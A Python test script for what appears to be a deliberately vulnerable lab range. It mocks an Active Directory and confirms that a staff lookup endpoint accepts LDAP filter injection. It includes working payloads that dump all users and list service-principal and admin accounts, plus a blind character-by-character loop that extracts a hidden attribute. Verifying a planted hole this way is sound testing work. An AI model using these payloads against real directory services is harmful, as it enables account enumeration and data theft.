#!/usr/bin/env python3
"""
Offline check of the staff directory lookup (A07) against an in-memory directory.

There is no domain controller in the local test stack, so this swaps the ldap3
connection used by the service for ldap3's MOCK_SYNC strategy, loads a few
entries shaped like the range's Active Directory, and drives the real
/api/staff/lookup handler through Flask's test client. It proves that injected
filter fragments are syntactically valid and change what the search returns.

Run inside the service container, from /opt/internal-api:

    python3 - < tests/ldap_mock_check.py
"""

import json
import string
import sys

from ldap3 import MOCK_SYNC, NONE, Connection, Server

import app as api

BASE = "DC=corp,DC=battleworld,DC=lan"
BIND_DN = "CN=svc_portal,OU=Service Accounts," + BASE
PERSON = ["top", "person", "organizationalPerson", "user"]

ENTRIES = [
    (BIND_DN, dict(objectClass=PERSON, objectCategory="person", cn="svc_portal", sAMAccountName="svc_portal",
                   userPassword="mock", description="LDAP bind account used by the customer portal and internal API")),
    ("CN=Andre Ortiz,OU=Staff," + BASE, dict(
        objectClass=PERSON, objectCategory="person", cn="Andre Ortiz", sAMAccountName="aortiz",
        mail="andre.ortiz@battleworld-health.example.com", title="Chief Executive Officer", department="Executive")),
    ("CN=Andrea Reed,OU=Staff," + BASE, dict(
        objectClass=PERSON, objectCategory="person", cn="Andrea Reed", sAMAccountName="areed",
        mail="andrea.reed@battleworld-health.example.com", title="Chief Financial Officer", department="Finance")),
    ("CN=Scott Gonzalez,OU=Staff," + BASE, dict(
        objectClass=PERSON, objectCategory="person", cn="Scott Gonzalez", sAMAccountName="sgonzalez",
        mail="scott.gonzalez@battleworld-health.example.com", title="Systems Administrator",
        department="Information Technology", adminCount="1")),
    ("CN=svc_sql,OU=Service Accounts," + BASE, dict(
        objectClass=PERSON, objectCategory="person", cn="svc_sql", sAMAccountName="svc_sql",
        servicePrincipalName="MSSQLSvc/iis01.corp.battleworld.lan:1433", description="SQL Server Service",
        adminCount="1")),
    ("CN=svc_scanner,OU=Service Accounts," + BASE, dict(
        objectClass=PERSON, objectCategory="person", cn="svc_scanner", sAMAccountName="svc_scanner",
        description="Copier Scan to Folder", info="Scan2Folder")),
    ("CN=WS01,OU=Workstations," + BASE, dict(
        objectClass=PERSON + ["computer"], objectCategory="computer", cn="WS01", sAMAccountName="WS01$")),
]


def fake_server(*args, **kwargs):
    return Server("mock-dc", get_info=NONE)


def fake_connection(server, **kwargs):
    conn = Connection(server, user=BIND_DN, password="mock", client_strategy=MOCK_SYNC)
    for dn, attrs in ENTRIES:
        conn.strategy.add_entry(dn, attrs)
    conn.bind()
    return conn


api.Server = fake_server
api.Connection = fake_connection
client = api.app.test_client()
failures = []


def lookup(name):
    resp = client.get("/api/staff/lookup", query_string={"name": name})
    return resp.status_code, json.loads(resp.get_data(as_text=True))


def check(description, condition, detail=""):
    print("  [%s] %s" % ("PASS" if condition else "FAIL", description))
    if not condition:
        failures.append(description)
        if detail:
            print("         %s" % detail)


def names(payload):
    return sorted(person["cn"] for person in payload.get("results", []))


code, data = lookup("ortiz")
check("A07 mock: ordinary lookup returns the one matching person",
      code == 200 and names(data) == ["Andre Ortiz"], json.dumps(data)[:300])
check("A07 mock: lookup returns cn, mail, title, department, description",
      code == 200 and sorted(k for k in data["results"][0] if k != "dn") ==
      ["cn", "department", "description", "mail", "title"], json.dumps(data)[:300])

code, data = lookup("*")
check("A07 mock: wildcard dumps every user object including service accounts",
      code == 200 and data["count"] == 6 and "svc_sql" in names(data) and "WS01" not in names(data),
      json.dumps(names(data)))

code, data = lookup("zz*)(servicePrincipalName=*")
check("A07 mock: injected (servicePrincipalName=*) lists only accounts with an SPN",
      code == 200 and names(data) == ["svc_sql"], json.dumps(data)[:300])

code, data = lookup("zz*)(adminCount=1")
check("A07 mock: injected (adminCount=1) lists only privileged accounts",
      code == 200 and names(data) == ["Scott Gonzalez", "svc_sql"], json.dumps(data)[:300])

# boolean oracle on an attribute the endpoint never returns
recovered = ""
alphabet = string.ascii_lowercase + string.digits + "!#@_-"
for _ in range(32):
    for char in alphabet:
        code, data = lookup("zz*)(&(sAMAccountName=svc_scanner)(info=%s%s*)" % (recovered, char))
        if code == 200 and data["count"] == 1:
            recovered += char
            break
    else:
        break
check("A07 mock: blind extraction of a non-returned attribute (info of svc_scanner)",
      recovered == "scan2folder", "recovered %r" % recovered)

code, data = lookup("*)(")
check("A07 mock: malformed fragment surfaces the LDAP filter error",
      code == 400 and "filter" in data and data.get("error") == "invalid directory filter", json.dumps(data)[:300])

sys.exit(1 if failures else 0)
